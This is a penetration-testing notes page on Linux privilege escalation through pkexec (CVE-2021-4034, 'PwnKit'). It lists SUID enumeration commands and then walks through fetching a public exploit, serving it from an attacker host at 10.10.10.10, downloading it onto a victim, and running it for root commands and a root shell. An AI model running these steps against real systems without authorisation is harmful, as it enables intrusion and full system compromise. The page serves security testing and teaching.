---
title: "SUID pkexec Abuse | Linux Privilege Escalation"
description: >-
  SUID (Pkexec) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: id-card
layout:
  title:
    visible: true
---

# SUID pkexec

## What It Is

SUID binaries execute with the privileges of their owner, often root. A vulnerable, outdated, or overly flexible SUID binary can read protected files, spawn a privileged shell, or execute attacker-controlled code. This specific page focuses on **SUID (Pkexec)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
find / -perm -4000 -type f 2>/dev/null
```

## Examples

{% hint style="info" %}
The **CVE-2021-4034** vulnerability (PwnKit) in **pkexec** of **polkit** allows local Linux privilege escalation. By using an incorrect validation of arguments, an attacker can execute code with root privileges. This critical flaw, easily exploitable, affects many distributions and requires an urgent update of polkit.
{% endhint %}

{% embed url="https://github.com/ly4k/PwnKit" %}

### Steps to exploit the SUID binary

**Identify files with the SUID bit enabled**

To search for files with SUID bit (allowing execution with owner privileges, often `root`), use the command:

```bash
find / -perm -4000 2>/dev/null
```

Among the results, identify the vulnerable binary **`pkexec`**.

<figure><img src="../../.gitbook/assets/image (2707).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Exploitation

**Download the exploit on the attacking machine**

From the attacker machine, download the exploit script:

```bash
curl -fsSL https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -o PwnKit
```

**Transfer the exploit to the victim machine**

To transfer the exploit, run a simple HTTP server on the attacking machine:

```bash
python3 -m http.server 80
```

On the victim machine, download the file and grant execution permissions:

```bash
wget http://10.10.10.10/PwnKit
```

```bash
chmod +x PwnKit
```

<figure><img src="../../.gitbook/assets/image (2708).png" alt=""><figcaption></figcaption></figure>

Run the exploit

Once the file is ready, you can execute commands with root privileges. For example:

* To display user ID (`id`):

```bash
./PwnKit '<command>'
```

```bash
./PwnKit 'id'
```

<figure><img src="../../.gitbook/assets/image (2709).png" alt=""><figcaption></figcaption></figure>

* To get a bash session with root privileges:

```bash
./PwnKit 'bash -p'
```

<figure><img src="../../.gitbook/assets/image (2710).png" alt=""><figcaption></figcaption></figure>
